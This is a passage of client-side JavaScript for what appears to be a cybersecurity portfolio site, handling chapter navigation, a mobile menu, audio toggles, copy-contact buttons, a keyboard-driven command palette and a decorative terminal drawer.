    document.getElementById(id)?.scrollIntoView({ behavior: 'smooth' });
  }

  document.querySelectorAll('[data-chapter-jump], .site-nav__link').forEach((el) => {
    el.addEventListener('click', (e) => {
      const id = el.getAttribute('data-chapter-jump') || el.getAttribute('data-chapter');
      if (id) {
        e.preventDefault();
        jumpToChapter(id);
      }
    });
  });

  document.querySelectorAll('.rail-pip').forEach((pip) => {
    pip.addEventListener('click', () => {
      const id = pip.getAttribute('data-rail-target');
      if (id) jumpToChapter(id);
    });
  });

  window.addEventListener('scroll', () => {
    const probe = window.scrollY + window.innerHeight * 0.35;
    let curId = 'hero';
    for (let i = chapterIds.length - 1; i >= 0; i--) {
      const el = document.getElementById(chapterIds[i]);
      if (el && el.offsetTop <= probe) {
        curId = chapterIds[i];
        break;
      }
    }
    document.querySelectorAll('.site-nav__link').forEach((a) => {
      a.classList.toggle('active', a.getAttribute('data-chapter') === curId);
    });
    document.querySelectorAll('.rail-pip').forEach((p) => {
      p.classList.toggle('is-active', p.getAttribute('data-rail-target') === curId);
    });
  }, { passive: true });

  const menuToggle = document.getElementById('menuToggle');
  const navLinks = document.getElementById('navLinks');
  menuToggle?.addEventListener('click', () => {
    const open = navLinks?.classList.toggle('open');
    menuToggle.setAttribute('aria-expanded', String(Boolean(open)));
  });
  navLinks?.querySelectorAll('a').forEach((a) => {
    a.addEventListener('click', () => navLinks.classList.remove('open'));
  });

  // Audio buttons
  const jazzToggleBtn = document.getElementById('jazzToggleBtn');
  const jazzToggleLabel = document.getElementById('jazzToggleLabel');
  const jazzWaveform = document.getElementById('jazzWaveform');
  const sfxToggleBtn = document.getElementById('sfxToggleBtn');
  const sfxToggleLabel = document.getElementById('sfxToggleLabel');

  function syncAudio() {
    jazzToggleBtn?.classList.toggle('is-active', soundEngine.jazzEnabled);
    if (jazzToggleLabel) jazzToggleLabel.textContent = soundEngine.jazzEnabled ? 'AMBIENT: ON' : 'AMBIENT';
    if (jazzWaveform) {
      if (soundEngine.jazzEnabled) jazzWaveform.removeAttribute('hidden');
      else jazzWaveform.setAttribute('hidden', '');
    }
    sfxToggleBtn?.classList.toggle('is-active', soundEngine.sfxEnabled);
    if (sfxToggleLabel) sfxToggleLabel.textContent = `SFX: ${soundEngine.sfxEnabled ? 'ON' : 'OFF'}`;
  }
  syncAudio();

  jazzToggleBtn?.addEventListener('click', () => {
    if (soundEngine.jazzEnabled) soundEngine.stopJazz();
    else soundEngine.startJazz();
    syncAudio();
  });
  sfxToggleBtn?.addEventListener('click', () => {
    soundEngine.sfxEnabled = !soundEngine.sfxEnabled;
    if (soundEngine.sfxEnabled) soundEngine.playClick();
    syncAudio();
  });

  document.getElementById('copyEmailHeroBtn')?.addEventListener('click', (e) => copyText(PROFILE.email, e.currentTarget));
  document.getElementById('copyEmailMainBtn')?.addEventListener('click', (e) => copyText(PROFILE.email, e.currentTarget));
  document.getElementById('copyPhoneMainBtn')?.addEventListener('click', (e) => copyText(PROFILE.phone, e.currentTarget));

  // Command Palette
  const cmdBackdrop = document.getElementById('cmdPaletteBackdrop');
  const cmdSearchInput = document.getElementById('cmdSearchInput');
  const cmdResults = document.getElementById('cmdResults');
  const CMD_ITEMS = [
    { label: '01 · Overview & 3D Portrait', tag: 'ACT', action: () => jumpToChapter('hero') },
    { label: '02 · Daily Ops & SOC Stream', tag: 'ACT', action: () => jumpToChapter('ops') },
    { label: '03 · Five Security Domains', tag: 'ACT', action: () => jumpToChapter('domains') },
    { label: '04 · Engineered Security Labs', tag: 'ACT', action: () => jumpToChapter('labs') },
    { label: '05 · 27-Tool Arsenal & Core Dumps', tag: 'ACT', action: () => jumpToChapter('arsenal') },
    { label: '06 · Direct Uplink', tag: 'ACT', action: () => jumpToChapter('contact') },
    ...LAB_PROJECTS.map((l) => ({ label: `Open Dossier: ${l.title}`, tag: 'LAB', action: () => openLabDossier(l.id) })),
    ...CORE_DUMP_ENTRIES.map((d) => ({ label: `Read Field Note: ${d.title}`, tag: 'NOTE', action: () => openDumpDossier(d.id) })),
    { label: 'Portrait Mode: Volumetric 3D', tag: 'SHADER', action: () => document.querySelector('[data-portrait-mode="volumetric"]')?.click() },
    { label: 'Portrait Mode: Bayer Dither', tag: 'SHADER', action: () => document.querySelector('[data-portrait-mode="dither"]')?.click() },
    { label: 'Portrait Mode: Point Matrix', tag: 'SHADER', action: () => document.querySelector('[data-portrait-mode="points"]')?.click() },
    { label: 'Toggle Kali Terminal Shell', tag: 'SHELL', action: () => setDrawerOpen(Boolean(terminalDrawer?.hasAttribute('hidden'))) },
    { label: 'Copy Email', tag: 'COPY', action: () => copyText(PROFILE.email) },
  ];

  let cmdFiltered = CMD_ITEMS;
  let cmdIdx = 0;
  function renderCmd(q) {
    if (!cmdResults) return;
    const low = q.trim().toLowerCase();
    cmdFiltered = low ? CMD_ITEMS.filter((i) => i.label.toLowerCase().includes(low) || i.tag.toLowerCase().includes(low)) : CMD_ITEMS;
    cmdIdx = 0;
    cmdResults.innerHTML = '';
    cmdFiltered.forEach((it, idx) => {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = `cmd-item hoverable ${idx === 0 ? 'is-active' : ''}`;
      b.innerHTML = `<span></span><span class="cmd-item-tag"></span>`;
      b.children[0].textContent = it.label;
      b.children[1].textContent = it.tag;
      b.addEventListener('click', () => {
        cmdBackdrop?.setAttribute('hidden', '');
        it.action();
      });
      cmdResults.appendChild(b);
    });
  }

  const openCmd = () => {
    if (!cmdBackdrop || !cmdSearchInput) return;
    soundEngine.playClick();
    cmdBackdrop.removeAttribute('hidden');
    cmdSearchInput.value = '';
    renderCmd('');
    window.setTimeout(() => cmdSearchInput.focus(), 40);
  };
  document.getElementById('cmdPaletteBtn')?.addEventListener('click', openCmd);
  document.getElementById('cmdCloseBtn')?.addEventListener('click', () => cmdBackdrop?.setAttribute('hidden', ''));
  cmdBackdrop?.addEventListener('click', (e) => {
    if (e.target === cmdBackdrop) cmdBackdrop.setAttribute('hidden', '');
  });
  cmdSearchInput?.addEventListener('input', () => renderCmd(cmdSearchInput.value));
  cmdSearchInput?.addEventListener('keydown', (e) => {
    if (e.key === 'ArrowDown' && cmdFiltered.length) {
      e.preventDefault();
      cmdIdx = (cmdIdx + 1) % cmdFiltered.length;
      cmdResults?.querySelectorAll('.cmd-item').forEach((el, i) => el.classList.toggle('is-active', i === cmdIdx));
    } else if (e.key === 'ArrowUp' && cmdFiltered.length) {
      e.preventDefault();
      cmdIdx = (cmdIdx - 1 + cmdFiltered.length) % cmdFiltered.length;
      cmdResults?.querySelectorAll('.cmd-item').forEach((el, i) => el.classList.toggle('is-active', i === cmdIdx));
    } else if (e.key === 'Enter' && cmdFiltered[cmdIdx]) {
      e.preventDefault();
      cmdBackdrop?.setAttribute('hidden', '');
      cmdFiltered[cmdIdx].action();
    }
  });

  window.addEventListener('keydown', (e) => {
    if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === 'k') {
      e.preventDefault();
      if (cmdBackdrop?.hasAttribute('hidden')) openCmd();
      else cmdBackdrop?.setAttribute('hidden', '');
      return;
    }
    if (e.key === 'Escape') {
      cmdBackdrop?.setAttribute('hidden', '');
      closeDossier();
      return;
    }
    const t = e.target;
    if (t instanceof HTMLElement && ['INPUT', 'TEXTAREA'].includes(t.tagName)) return;
    if (e.key === '`') {
      e.preventDefault();
      setDrawerOpen(Boolean(terminalDrawer?.hasAttribute('hidden')));
    } else if (e.key >= '1' && e.key <= '6' && !e.metaKey && !e.ctrlKey) {
      e.preventDefault();
      jumpToChapter(chapterIds[Number(e.key) - 1]);
    }
  });
});
